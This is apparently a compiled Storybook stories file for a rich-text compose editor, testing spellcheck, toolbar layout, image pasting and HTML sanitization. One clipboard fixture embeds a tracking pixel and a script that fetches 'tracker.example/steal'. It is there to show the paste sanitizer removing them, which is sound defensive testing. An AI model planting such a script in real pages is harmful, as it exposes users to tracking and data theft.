import{j as i,r as N}from"./iframe-DcQUd8TX.js";import{s as X}from"./adopted-html-BBdtlCQO.js";import{C as le}from"./compose-language-chip-DcPppuAO.js";import{C as ce}from"./compose-mode-toggle-B1Use-fg.js";import{n as de,R as _,f as pe}from"./rich-text-editor-C_MLEmzq.js";import{openSpellcheckWorker as J}from"./rich-text-spellcheck-worker-provider-YyhS9dcq.js";import"./preload-helper-PPVm8Dsz.js";import"./purify.es-BGCr_sdL.js";import"./cn-IyxL_b2c.js";import"./compose-language-CJEF9U2W.js";import"./roving-focus-CkWdRqxJ.js";import"./button-BBLZgXZ0.js";import"./rich-text-document-4UKiI8tF.js";import"./index-CsGyoAsy.js";import"./index-CcGK8Ayw.js";import"./createLucideIcon-cebxmw7o.js";import"./eye-off-DQrDIjeM.js";import"./use-match-media-A4L6YQ7p.js";import"./overlay-scope-CzL74yMH.js";import"./keymap-dispatch-DTaqnLKC.js";import"./bottom-sheet-Al9-8Ao0.js";import"./use-modal-focus-DCx9g8B5.js";import"./popover-menu-B5fxXjoH.js";import"./circle-alert-CGF2Gdx6.js";import"./loader-circle-D72zYNwN.js";import"./attachment-file-lxgUGUUR.js";import"./undo-2-BeUrxZmT.js";import"./rich-text-spellcheck-provider-J8m9wz6A.js";const he=new Set(["a","again","agenda","and","are","attached","budget","confirm","figures","for","is","i","meeting","notes","report","schedule","separately","the","this","today","tomorrow","well","will"]),me=e=>he.has(de(e)),{expect:n,userEvent:h,waitFor:r}=__STORYBOOK_MODULE_TEST__,et={title:"Text editing/RichTextEditor",component:_,parameters:{layout:"centered",docs:{description:{component:`The frame is the compose body region at its real geometry — a column with a
height of its own — so the editor is shown claiming the space a composer
gives it rather than only the space its own text needs.`}}},decorators:[e=>i.jsx("div",{"data-testid":"body-area",className:"flex h-[420px] w-[640px] flex-col overflow-auto rounded-md border border-line bg-canvas",children:i.jsx(e,{})})]},$=["<h2>Quarterly numbers</h2>","<p>Highlights <strong>this quarter</strong>, with the detail below.</p>","<ul><li>Revenue up 14%</li><li>Costs flat</li></ul>","<table><thead><tr><th>Region</th><th>Total</th></tr></thead>","<tbody><tr><td>EMEA</td><td>412</td></tr>","<tr><td>Americas</td><td>388</td></tr></tbody></table>",'<p>Source: <a href="https://example.com/report">the full report</a>.</p>'].join(""),ue=['<meta charset="utf-8">',"<!--[if gte mso 9]><xml><w:WordDocument/></xml><![endif]-->","<style>.hdr{color:#c00}</style>",'<h3 class="hdr" style="color:#c00;font-family:Verdana">Release checklist</h3>','<ol><li style="margin:0">Cut the tag</li><li>Publish the images</li></ol>','<table style="border:2px dashed #c00"><tbody>',"<tr><th>Step</th><th>Owner</th></tr>","<tr><td>Tag</td><td>Ada</td></tr></tbody></table>",'<img src="http://tracker.example/px.gif" width="1" height="1">','<script>fetch("https://tracker.example/steal")<\/script>'].join(""),ge="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSIyNDAiIGhlaWdodD0iMTIwIj48cmVjdCB3aWR0aD0iMjQwIiBoZWlnaHQ9IjEyMCIgcng9IjEyIiBmaWxsPSIjMzc4MGY2Ii8+PGNpcmNsZSBjeD0iNjAiIGN5PSI2MCIgcj0iMzIiIGZpbGw9IiNmZmYiLz48L3N2Zz4=",we="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSIxNjAwIiBoZWlnaHQ9IjQwMCI+PHJlY3Qgd2lkdGg9IjE2MDAiIGhlaWdodD0iNDAwIiBmaWxsPSIjZTJlOGYwIi8+PHRleHQgeD0iNDAiIHk9IjIyMCIgZm9udC1mYW1pbHk9InNhbnMtc2VyaWYiIGZvbnQtc2l6ZT0iOTYiIGZpbGw9IiMzMzQxNTUiPjE2MDAgd2lkZTwvdGV4dD48L3N2Zz4=",ye=["<p>The new mark:</p>",`<p><img src="${ge}" alt="The mark"></p>`,"<p>And the header it sits in:</p>",`<p><img src="${we}" alt="The header, 1600 wide"></p>`,"<p>Let me know which one reads better.</p>"].join(""),R={name:"Empty",args:{}},P={name:"Rich content with a table",args:{initialHtml:$}},y={name:"After pasting a web page",args:{initialHtml:X(ue)}},b={tags:["!dev"],name:"After pasting images",args:{initialHtml:X(ye)},play:async({canvasElement:e})=>{const t=e.querySelector("[data-testid=compose-body]");if(!t)throw new Error("the editor is not mounted");const a=[...t.querySelectorAll("img")];await n(a).toHaveLength(2),await n(a[0]).toHaveAttribute("alt","The mark"),await r(()=>n(a.every(o=>o.naturalWidth>0)).toBe(!0)),await n(a[1].naturalWidth).toBe(1600);for(const o of a)await n(o.getBoundingClientRect().width).toBeGreaterThan(0),await n(o.getBoundingClientRect().width).toBeLessThanOrEqual(t.clientWidth)}},f={tags:["!dev"],name:"Clicking below the last line",args:{initialHtml:"<p>Sounds good. See you at 12:30.</p>"},play:async({canvasElement:e})=>{const t=e.querySelector("[data-testid=body-area]"),a=e.querySelector("[data-testid=compose-body]");if(!t||!a)throw new Error("the editor is not mounted");const o=t.getBoundingClientRect(),s=document.elementFromPoint(o.left+o.width/2,Math.min(o.bottom-12,window.innerHeight-2));await n(a.contains(s)).toBe(!0),await h.click(a),await n(a).toHaveFocus()}},be=()=>{const[e,t]=N.useState("nl"),[a,o]=N.useState("rich");return i.jsxs(i.Fragment,{children:[i.jsx(le,{language:e,languages:["nl","en","de"],source:e==="nl"?"detected":"manual",onSelect:t}),i.jsx(ce,{mode:a,onToggle:()=>o(a==="plain"?"rich":"plain")})]})},G=i.jsx(be,{}),k={name:"Toolbar with the language chip and the mode toggle",args:{initialHtml:$,lang:"nl",trailing:G}},v={tags:["!dev"],name:"Toolbar at 390",args:{initialHtml:$,lang:"nl",trailing:G},decorators:[e=>i.jsx("div",{"data-testid":"body-area",className:"flex h-[420px] w-[390px] flex-col overflow-auto rounded-md border border-line bg-canvas",children:i.jsx(e,{})})],play:async({canvasElement:e})=>{const t=e.querySelector("[data-testid=body-area]"),a=e.querySelector("[data-testid=compose-format-cluster]"),o=e.querySelector("[data-testid=compose-mode-toggle]"),s=e.querySelector("[data-testid=compose-language-chip]");if(!t||!a||!o||!s)throw new Error("the toolbar is not mounted");await n(a.scrollWidth).toBeGreaterThan(a.clientWidth);const l=t.getBoundingClientRect().right+1;await n(o.getBoundingClientRect().right).toBeLessThanOrEqual(l),await n(s.getBoundingClientRect().left).toBeGreaterThanOrEqual(t.getBoundingClientRect().left),await n(s.getBoundingClientRect().right).toBeLessThanOrEqual(l)}},p="Ths report is redy today, and the notes are attachd.",z="De vergaderingg gaat over de begrooting.",u={provider:J},fe=e=>({provider:async t=>({language:t,onStatus:a=>{a({state:"opening",language:t,bytesLoaded:0,bytesTotal:e});const o=setInterval(()=>a({state:"opening",language:t,bytesLoaded:Math.round(e/4),bytesTotal:e}),500);return()=>clearInterval(o)},check:a=>Promise.resolve({requestId:a.requestId,revision:a.revision,findings:[]}),suggest:a=>Promise.resolve({requestId:a.requestId,word:a.word,suggestions:[]}),close:()=>{}})}),ke={provider:async e=>({language:e,onStatus:t=>(t({state:"failed",language:e,reason:"download",detail:`/spellcheck/dictionaries/${e}/index.dic answered 503`}),()=>{}),check:t=>Promise.resolve({requestId:t.requestId,revision:t.revision,findings:[]}),suggest:t=>Promise.resolve({requestId:t.requestId,word:t.word,suggestions:[]}),close:()=>{}})},ee=[],ve={provider:async()=>({language:"en",onStatus:e=>(e({state:"ready",language:"en"}),()=>{}),check:e=>(ee.push(e.requestId),Promise.resolve({requestId:e.requestId,revision:e.revision-1,findings:e.spans.flatMap(t=>pe(t.text,me).map(a=>({spanId:t.spanId,start:a.start,end:a.end,kind:"spelling",suggestions:[]})))})),suggest:e=>Promise.resolve({requestId:e.requestId,word:e.word,suggestions:[]}),close:()=>{}})},c=e=>{const t=[];return CSS.highlights.forEach((a,o)=>{o==="spell-error"&&a.forEach(s=>{e.contains(s.startContainer)&&t.push(s)})}),t},w=e=>c(e).map(t=>[t.startOffset,t.endOffset]),d=e=>{const t=e.querySelector("[data-testid=compose-body]");if(!t)throw new Error("the editor is not mounted");return t},S={tags:["!dev"],name:"Spellcheck marks (worker provider)",args:{initialHtml:`<p>${p}</p>`,lang:"en",spellcheck:u},play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(w(t)).toEqual([[0,3],[14,18],[44,51]]),{timeout:5e3}),await n(t.getAttribute("spellcheck")).toBe("false"),await n(t.textContent).toBe(p),await n(t.querySelectorAll("[data-lexical-text]")).toHaveLength(1),t.focus(),Y(t,17),await r(()=>n(w(t)).toEqual([[0,3],[44,51]]),{timeout:5e3})}},x={tags:["!dev"],name:"Spellcheck in Dutch (real dictionary)",args:{initialHtml:`<p>${z}</p>`,lang:"nl",spellcheck:u},play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(w(t)).toEqual([[3,15],[29,39]]),{timeout:15e3}),await n(t.getAttribute("spellcheck")).toBe("false")}},E={tags:["!dev"],name:"Spellcheck while the dictionary downloads",args:{initialHtml:`<p>${z}</p>`,lang:"nl",spellcheck:fe(702464)},play:async({canvasElement:e})=>{const t=d(e);await n(t.getAttribute("spellcheck")).toBe("true"),await n(c(t)).toHaveLength(0);const a=await r(()=>{const s=e.querySelector("[data-testid=spellcheck-notice]");return n(s).not.toBeNull(),s},{timeout:12e3});await n(a.textContent).toContain("Nederlands"),await n(a.textContent).toContain("686 KB");const o=a.querySelector("[data-testid=spellcheck-cancel]");if(!o)throw new Error("a download nobody can stop is not a download");await h.click(o),await r(()=>n(e.querySelector("[data-testid=spellcheck-retry]")).not.toBeNull()),await n(t.getAttribute("spellcheck")).toBe("true")}},T={tags:["!dev"],name:"Spellcheck when the dictionary fails to load",args:{initialHtml:`<p>${z}</p>`,lang:"nl",spellcheck:ke},play:async({canvasElement:e})=>{const t=d(e),a=await r(()=>{const s=e.querySelector("[data-testid=spellcheck-detail]");return n(s).not.toBeNull(),s});await n(a.textContent).toContain("answered 503"),await n(e.querySelector("[data-testid=spellcheck-retry]")).not.toBeNull();const o=e.querySelector("[data-testid=spellcheck-report]");await n(o?.href).toContain("issues/new?title="),await n(t.getAttribute("spellcheck")).toBe("true"),await n(c(t)).toHaveLength(0)}},B={tags:["!dev"],name:"Spellcheck with no dictionary for the language",args:{initialHtml:"<p>Vielen Dank für den Bericht.</p>",lang:"de",spellcheck:u},play:async({canvasElement:e})=>{const t=d(e);await n(t.getAttribute("spellcheck")).toBe("true"),await n(c(t)).toHaveLength(0)}},C={tags:["!dev"],name:"Spellcheck drops a stale answer",args:{initialHtml:`<p>${p}</p>`,lang:"en",spellcheck:ve},play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(ee.length).toBeGreaterThan(0),{timeout:5e3}),await n(c(t)).toHaveLength(0),await n(t.textContent).toBe(p)}},te=["Ths is the agenda for tomorow.","I attachd the budgt figures and the meetign notes,","and will confrm the schedual seperately."].join(" "),ae=(e,t)=>({onAddWord:t,provider:async a=>{const o=await J(a);return o?{...o,suggest:s=>new Promise(l=>{setTimeout(()=>l(o.suggest(s)),e)})}:null}}),Z=(e,t)=>{for(const a of c(e))if((a.startContainer.textContent??"").slice(a.startOffset,a.endOffset)===t)return a.getBoundingClientRect();throw new Error(`"${t}" carries no mark`)},U=e=>({clientX:e.left+e.width/2,clientY:e.top+e.height/2}),ne=(e,t,{pointerType:a="mouse",button:o=0}={})=>{e.dispatchEvent(new PointerEvent("pointerdown",{bubbles:!0,pointerType:a,button:o,...U(Z(e,t))}))},oe=(e,t,{pointerType:a="mouse",travel:o=0,button:s=0}={})=>{const l=U(Z(e,t));e.dispatchEvent(new PointerEvent("pointerup",{bubbles:!0,pointerType:a,button:s,...l,clientX:l.clientX+o}))},O=(e,t,a={})=>{ne(e,t,a),oe(e,t,a)},re=(e,t)=>O(e,t,{pointerType:"touch"}),Q=(e,t)=>O(e,t),Y=(e,t)=>{const a=e.querySelector("[data-lexical-text]");e.ownerDocument.getSelection()?.setPosition(a?.firstChild??null,t)},se=e=>e.querySelector("[data-lexical-text]")?.textContent??"",V=(e,t)=>Y(e,se(e).indexOf(t)+1),Se=e=>Y(e,se(e).length),W=(e,t)=>[...e.ownerDocument.body.querySelectorAll(`[data-testid=${t}]`)],m=(e,t)=>e.ownerDocument.body.querySelector(t),H={tags:["!dev"],name:"Spellcheck suggestions",args:{initialHtml:`<p>${p}</p>`,lang:"en",spellcheck:ae(600)},play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(c(t).length).toBe(3),{timeout:5e3}),Q(t,"attachd"),await r(()=>n(m(e,"[data-testid=spell-menu]")).toBeTruthy()),await n(W(e,"spell-suggestion-skeleton")).toHaveLength(3),await r(()=>n(W(e,"spell-suggestion").map(o=>o.textContent)).toEqual(["attach","attached","attache","attach d"]),{timeout:5e3});const a=W(e,"spell-suggestion").find(o=>o.textContent==="attached");if(!a)throw new Error("no suggestion to pick");await h.click(a),await n(t.textContent).toBe(p.replace("attachd","attached")),await r(()=>n(c(t).length).toBe(2),{timeout:5e3}),t.focus(),await h.keyboard("{Control>}z{/Control}"),await r(()=>n(t.textContent).toBe(p),{timeout:5e3})}},I={tags:["!dev"],name:"Spellcheck menu at the right edge of a narrow editor",args:{initialHtml:`<p>${te}</p>`,lang:"en",spellcheck:u},decorators:[e=>i.jsx("div",{"data-testid":"body-area",className:"flex h-[260px] w-[320px] flex-col overflow-hidden rounded-md border border-line bg-canvas",children:i.jsx(e,{})})],play:async({canvasElement:e})=>{const t=d(e),a=e.querySelector("[data-testid=body-area]");if(!a)throw new Error("the narrow frame is not mounted");await r(()=>n(c(t).length).toBeGreaterThan(0),{timeout:5e3}),Q(t,"confrm");const o=await r(()=>{const l=m(e,"[data-testid=spell-menu]");if(!l)throw new Error("the menu has not opened yet");return l});await n(a.contains(o)).toBe(!1);const s=o.getBoundingClientRect();await n(s.left).toBeGreaterThanOrEqual(0),await n(s.right).toBeLessThanOrEqual(window.innerWidth),await n(m(e,"[data-testid=spell-ignore]")?.textContent).toBe("Ignore for now")}},M={tags:["!dev"],name:"Spellcheck ignores a word for the session",args:{initialHtml:`<p>${p}</p>`,lang:"en",spellcheck:u},play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(c(t).length).toBe(3),{timeout:5e3}),Q(t,"attachd");const[a]=await r(()=>{const o=W(e,"spell-ignore");return n(o).toHaveLength(1),o});if(!a)throw new Error("the menu offers no way to ignore");await h.click(a),await r(()=>n(c(t).length).toBe(2)),t.focus(),Se(t),await h.keyboard(" Attachd again."),await r(()=>n(c(t).filter(o=>(o.startContainer.textContent??"").slice(o.startOffset,o.endOffset).toLowerCase()==="attachd")).toHaveLength(0),{timeout:5e3})}},q={tags:["!dev"],name:"Spellcheck opens on a click",args:{initialHtml:`<p>${p}</p>`,lang:"en",spellcheck:u},play:async({canvasElement:e})=>{const t=d(e),a=[[0,3],[14,18],[44,51]];await r(()=>n(w(t)).toEqual(a),{timeout:5e3}),t.focus(),ne(t,"redy"),V(t,"redy"),oe(t,"redy"),await r(()=>n(m(e,"[data-testid=spell-word]")?.textContent).toBe("redy")),await new Promise(o=>setTimeout(o,600)),await n(w(t)).toEqual(a),await h.keyboard("{Escape}"),await r(()=>n(m(e,"[data-testid=spell-menu]")).toBeNull()),V(t,"redy"),t.dispatchEvent(new KeyboardEvent("keydown",{key:"ArrowLeft",bubbles:!0})),await r(()=>n(w(t)).toEqual([[0,3],[44,51]]),{timeout:5e3})}},g={tags:["!dev"],name:"Spellcheck corrections on a phone",globals:{viewport:{value:"mobile"}},args:{initialHtml:`<p>${p}</p>`,lang:"en",spellcheck:u},decorators:[e=>i.jsx("div",{"data-testid":"body-area",className:"relative flex h-[560px] w-[360px] flex-col overflow-hidden rounded-md border border-line bg-canvas",children:i.jsx(e,{})})],play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(c(t).length).toBe(3),{timeout:5e3}),re(t,"redy"),await r(()=>n(m(e,"[data-testid=spell-menu]")).toBeTruthy()),await n(m(e,"[aria-label='Close corrections']")).toBeTruthy()}},L={...g,tags:["!dev"],name:"Spellcheck leaves a drag and the right button alone",play:async({canvasElement:e})=>{const t=d(e);await r(()=>n(c(t).length).toBe(3),{timeout:5e3});const a=()=>m(e,"[data-testid=spell-menu]");O(t,"redy",{pointerType:"touch",travel:40}),await n(a()).toBeNull(),O(t,"redy",{travel:40}),await n(a()).toBeNull(),O(t,"redy",{button:2}),await n(a()).toBeNull();const o=new MouseEvent("contextmenu",{bubbles:!0,cancelable:!0,...U(Z(t,"redy"))});t.dispatchEvent(o),await n(o.defaultPrevented).toBe(!1),await n(a()).toBeNull(),re(t,"redy"),await r(()=>n(a()).toBeTruthy()),await h.click(m(e,"[aria-label='Close corrections']")),await r(()=>n(a()).toBeNull()),await r(()=>n(document.activeElement).toBe(t))}},ie=()=>{const[e,t]=N.useState([]),a=N.useMemo(()=>ae(450,o=>t(s=>[...s,o])),[]);return i.jsxs(i.Fragment,{children:[i.jsx(_,{initialHtml:`<p>${te}</p><p>Anything you type here is checked the same way.</p>`,lang:"en",spellcheck:a,trailing:G}),i.jsx("p",{"data-testid":"spell-added-words",className:"shrink-0 border-t border-line px-3 py-2 text-xs text-fg-subtle",children:e.length===0?"Added to the dictionary: nothing yet.":`Added to the dictionary: ${e.join(", ")}.`})]})},D={name:"Spellcheck playground",render:()=>i.jsx(ie,{})},j={name:"Spellcheck playground on a phone",globals:{viewport:{value:"mobile"}},render:()=>i.jsx(ie,{}),decorators:[e=>i.jsx("div",{"data-testid":"body-area",className:"relative flex h-[640px] w-[360px] flex-col overflow-hidden rounded-md border border-line bg-canvas",children:i.jsx(e,{})})]},A={tags:["!dev"],name:"Toolbar over a scrolled body",args:{initialHtml:`${$}${"<p>Another line of the message.</p>".repeat(30)}`,lang:"nl",trailing:G},play:async({canvasElement:e})=>{const t=e.querySelector("[data-testid=body-area]"),a=e.querySelector("[data-testid=compose-mode-toggle]");if(!t||!a)throw new Error("the toolbar is not mounted");t.scrollTop=400,await n(t.scrollTop).toBeGreaterThan(0),await n(a.getBoundingClientRect().top-t.getBoundingClientRect().top).toBeLessThan(60)}},xe=async e=>{const t=document.createElement("canvas");t.width=480,t.height=200;const a=t.getContext("2d");if(!a)throw new Error("no 2d canvas to draw the screenshot on");a.fillStyle="#e2e8f0",a.fillRect(0,0,480,200),a.fillStyle="#3780f6";for(const[l,K]of[60,120,90,160].entries())a.fillRect(40+l*110,180-K,70,K);const o=await new Promise(l=>t.toBlob(l,"image/png"));if(!o)throw new Error("the screenshot could not be encoded");const s=new DataTransfer;s.items.add(new File([o],"chart.png",{type:"image/png"})),e.dispatchEvent(new ClipboardEvent("paste",{clipboardData:s,bubbles:!0,cancelable:!0}))},Ee={attach:(e,t)=>{for(const a of e)t?.stored(a,`${a.name}@remit`)},owns:e=>e.endsWith("@remit"),resolve:async()=>null,onRemoved:()=>()=>{}},Te=()=>{const[e,t]=N.useState("");return i.jsxs(i.Fragment,{children:[i.jsx(_,{initialHtml:"<p>This week's numbers:</p>",onChange:a=>t(a.html),inlineImages:Ee}),i.jsx("output",{"data-testid":"outgoing-html",className:"sr-only",children:e})]})},F={tags:["!dev"],name:"Pasting a screenshot inline",render:()=>i.jsx(Te,{}),play:async({canvasElement:e})=>{const t=e.querySelector("[data-testid=compose-body]"),a=e.querySelector("[data-testid=outgoing-html]");if(!t||!a)throw new Error("the editor is not mounted");await h.click(t),await xe(t);const o=await r(()=>{const s=t.querySelector("img");if(!s)throw new Error("the screenshot is not in the body");return s});await n(o).toHaveAttribute("alt","chart.png"),await r(()=>n(o.naturalWidth).toBe(480)),await r(()=>n(a.textContent).toContain('src="cid:chart.png@remit"'))}};R.parameters={...R.parameters,docs:{...R.parameters?.docs,source:{originalSource:`{
  name: "Empty",
  args: {}
}`,...R.parameters?.docs?.source}}};P.parameters={...P.parameters,docs:{...P.parameters?.docs,source:{originalSource:`{
  name: "Rich content with a table",
  args: {
    initialHtml: RICH_DOCUMENT
  }
}`,...P.parameters?.docs?.source}}};y.parameters={...y.parameters,docs:{...y.parameters?.docs,source:{originalSource:`{
  name: "After pasting a web page",
  args: {
    initialHtml: sanitizeAdoptedHtml(CLIPBOARD_HTML)
  }
}`,...y.parameters?.docs?.source},description:{story:`The document after that clipboard has gone through the paste profile: the
heading, the list and the table survive; the styling, the pixel and the
script do not.`,...y.parameters?.docs?.description}}};b.parameters={...b.parameters,docs:{...b.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "After pasting images",
  args: {
    initialHtml: sanitizeAdoptedHtml(CLIPBOARD_WITH_IMAGES)
  },
  play: async ({
    canvasElement
  }) => {
    const editable = canvasElement.querySelector<HTMLElement>("[data-testid=compose-body]");
    if (!editable) throw new Error("the editor is not mounted");
    const images = [...editable.querySelectorAll("img")];
    await expect(images).toHaveLength(2);
    await expect(images[0]).toHaveAttribute("alt", "The mark");

    // A width read before the picture decodes is 0, and 0 is under every
    // bound this would like to assert.
    await waitFor(() => expect(images.every(image => image.naturalWidth > 0)).toBe(true));
    await expect(images[1].naturalWidth).toBe(1600);
    for (const image of images) {
      await expect(image.getBoundingClientRect().width).toBeGreaterThan(0);
      await expect(image.getBoundingClientRect().width).toBeLessThanOrEqual(editable.clientWidth);
    }
  }
}`,...b.parameters?.docs?.source},description:{story:`The pictures are in the document rather than gone from it (#684), and the
oversized one is drawn at the width the composer has rather than pushing the
message sideways. Whether a \`data:\` image survives the trip to a given
recipient is a separate question, and #679 is where it is answered.`,...b.parameters?.docs?.description}}};f.parameters={...f.parameters,docs:{...f.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Clicking below the last line",
  args: {
    initialHtml: "<p>Sounds good. See you at 12:30.</p>"
  },
  play: async ({
    canvasElement
  }) => {
    const area = canvasElement.querySelector<HTMLElement>("[data-testid=body-area]");
    const editable = canvasElement.querySelector<HTMLElement>("[data-testid=compose-body]");
    if (!area || !editable) throw new Error("the editor is not mounted");
    const box = area.getBoundingClientRect();
    const underTheText = document.elementFromPoint(box.left + box.width / 2, Math.min(box.bottom - 12, window.innerHeight - 2));
    await expect(editable.contains(underTheText)).toBe(true);
    await userEvent.click(editable);
    await expect(editable).toHaveFocus();
  }
}`,...f.parameters?.docs?.source},description:{story:`A short message leaves most of the body region empty. That region belongs to
the document: the point far below the last line is the editable, and a click
there lands in it.`,...f.parameters?.docs?.description}}};k.parameters={...k.parameters,docs:{...k.parameters?.docs,source:{originalSource:`{
  name: "Toolbar with the language chip and the mode toggle",
  args: {
    initialHtml: RICH_DOCUMENT,
    lang: "nl",
    trailing: pinnedControls
  }
}`,...k.parameters?.docs?.source},description:{story:"The toolbar as compose ships it: the formatting cluster, then the two pinned controls.",...k.parameters?.docs?.description}}};v.parameters={...v.parameters,docs:{...v.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Toolbar at 390",
  args: {
    initialHtml: RICH_DOCUMENT,
    lang: "nl",
    trailing: pinnedControls
  },
  decorators: [Story => <div data-testid="body-area" className="flex h-[420px] w-[390px] flex-col overflow-auto rounded-md border border-line bg-canvas">
                <Story />
            </div>],
  play: async ({
    canvasElement
  }) => {
    const frame = canvasElement.querySelector<HTMLElement>("[data-testid=body-area]");
    const cluster = canvasElement.querySelector<HTMLElement>("[data-testid=compose-format-cluster]");
    const toggle = canvasElement.querySelector<HTMLElement>("[data-testid=compose-mode-toggle]");
    const chip = canvasElement.querySelector<HTMLElement>("[data-testid=compose-language-chip]");
    if (!frame || !cluster || !toggle || !chip) throw new Error("the toolbar is not mounted");
    await expect(cluster.scrollWidth).toBeGreaterThan(cluster.clientWidth);
    const edge = frame.getBoundingClientRect().right + 1;
    await expect(toggle.getBoundingClientRect().right).toBeLessThanOrEqual(edge);
    await expect(chip.getBoundingClientRect().left).toBeGreaterThanOrEqual(frame.getBoundingClientRect().left);
    await expect(chip.getBoundingClientRect().right).toBeLessThanOrEqual(edge);
  }
}`,...v.parameters?.docs?.source},description:{story:`At 390 the formatting cluster runs out of room. It scrolls inside its own
strip and both pinned controls stay at the right edge, rather than the
cluster pushing them off the screen — which is what a flex child without
\`min-w-0\` does. Two letters is what makes room for a second pinned item here.`,...v.parameters?.docs?.description}}};S.parameters={...S.parameters,docs:{...S.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck marks (worker provider)",
  args: {
    initialHtml: \`<p>\${MISSPELT}</p>\`,
    lang: "en",
    spellcheck: workerSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(spellMarkOffsets(editable)).toEqual([[0, 3], [14, 18], [44, 51]]), {
      timeout: 5000
    });
    await expect(editable.getAttribute("spellcheck")).toBe("false");
    await expect(editable.textContent).toBe(MISSPELT);
    await expect(editable.querySelectorAll("[data-lexical-text]")).toHaveLength(1);

    // The word the caret sits in is left alone until the writer moves on.
    editable.focus();
    caretTo(editable, 17);
    await waitFor(() => expect(spellMarkOffsets(editable)).toEqual([[0, 3], [44, 51]]), {
      timeout: 5000
    });
  }
}`,...S.parameters?.docs?.source},description:{story:`The marks a provider produced, drawn through the CSS Custom Highlight
registry: two misspelt words carry a squiggle, the browser's own checking is
off while ours is on, and the document holds nothing that was not typed.`,...S.parameters?.docs?.description}}};x.parameters={...x.parameters,docs:{...x.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck in Dutch (real dictionary)",
  args: {
    initialHtml: \`<p>\${DUTCH}</p>\`,
    lang: "nl",
    spellcheck: workerSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(spellMarkOffsets(editable)).toEqual([[3, 15], [29, 39]]), {
      timeout: 15000
    });
    await expect(editable.getAttribute("spellcheck")).toBe("false");
  }
}`,...x.parameters?.docs?.source},description:{story:`The same worker on a Dutch message, against OpenTaal's 180,745 entries. Two
Dutch misspellings carry a squiggle and every other Dutch word does not —
which is the whole point, since a Dutch message in an English-configured
Chrome gets a squiggle under every word.`,...x.parameters?.docs?.description}}};E.parameters={...E.parameters,docs:{...E.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck while the dictionary downloads",
  args: {
    initialHtml: \`<p>\${DUTCH}</p>\`,
    lang: "nl",
    spellcheck: stalledSpellcheck(702_464)
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await expect(editable.getAttribute("spellcheck")).toBe("true");
    await expect(spellMarks(editable)).toHaveLength(0);
    const notice = await waitFor(() => {
      const row = canvasElement.querySelector<HTMLElement>("[data-testid=spellcheck-notice]");
      expect(row).not.toBeNull();
      return row as HTMLElement;
    }, {
      timeout: 12000
    });
    await expect(notice.textContent).toContain("Nederlands");
    await expect(notice.textContent).toContain("686 KB");
    const cancel = notice.querySelector<HTMLElement>("[data-testid=spellcheck-cancel]");
    if (!cancel) throw new Error("a download nobody can stop is not a download");
    await userEvent.click(cancel);
    await waitFor(() => expect(canvasElement.querySelector("[data-testid=spellcheck-retry]")).not.toBeNull());
    await expect(editable.getAttribute("spellcheck")).toBe("true");
  }
}`,...E.parameters?.docs?.source},description:{story:`Fourteen seconds of a composer that looks like it has no opinion about
spelling is the failure this must not have. The browser keeps checking, the
banner names the language and its size once the wait is long enough to be
worth mentioning, and cancelling leaves the writer with a way back.`,...E.parameters?.docs?.description}}};T.parameters={...T.parameters,docs:{...T.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck when the dictionary fails to load",
  args: {
    initialHtml: \`<p>\${DUTCH}</p>\`,
    lang: "nl",
    spellcheck: refusedSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    const detail = await waitFor(() => {
      const row = canvasElement.querySelector<HTMLElement>("[data-testid=spellcheck-detail]");
      expect(row).not.toBeNull();
      return row as HTMLElement;
    });
    await expect(detail.textContent).toContain("answered 503");
    await expect(canvasElement.querySelector("[data-testid=spellcheck-retry]")).not.toBeNull();
    const report = canvasElement.querySelector<HTMLAnchorElement>("[data-testid=spellcheck-report]");
    await expect(report?.href).toContain("issues/new?title=");
    await expect(editable.getAttribute("spellcheck")).toBe("true");
    await expect(spellMarks(editable)).toHaveLength(0);
  }
}`,...T.parameters?.docs?.source},description:{story:`The dead squiggle-free editor is the worst outcome, so a failure says which
file, what it answered, and where to report it — and hands the spelling back
to the browser rather than leaving nobody checking.`,...T.parameters?.docs?.description}}};B.parameters={...B.parameters,docs:{...B.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck with no dictionary for the language",
  args: {
    initialHtml: \`<p>Vielen Dank für den Bericht.</p>\`,
    lang: "de",
    spellcheck: workerSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await expect(editable.getAttribute("spellcheck")).toBe("true");
    await expect(spellMarks(editable)).toHaveLength(0);
  }
}`,...B.parameters?.docs?.source},description:{story:"A language the build carries no dictionary for: the browser keeps checking.",...B.parameters?.docs?.description}}};C.parameters={...C.parameters,docs:{...C.parameters?.docs,source:{originalSource:`{
  tags: ["!dev"],
  name: "Spellcheck drops a stale answer",
  args: {
    initialHtml: \`<p>\${MISSPELT}</p>\`,
    lang: "en",
    spellcheck: staleSpellcheck
  },
  play: async ({
    canvasElement
  }) => {
    const editable = writingSurface(canvasElement);
    await waitFor(() => expect(staleAnswers.length).toBeGreaterThan(0), {
      timeout: 5000
    });
    await expect(spellMarks(editable)).toHaveLength(0);
    await expect(editable.textContent).toBe(MISSPELT);
  }
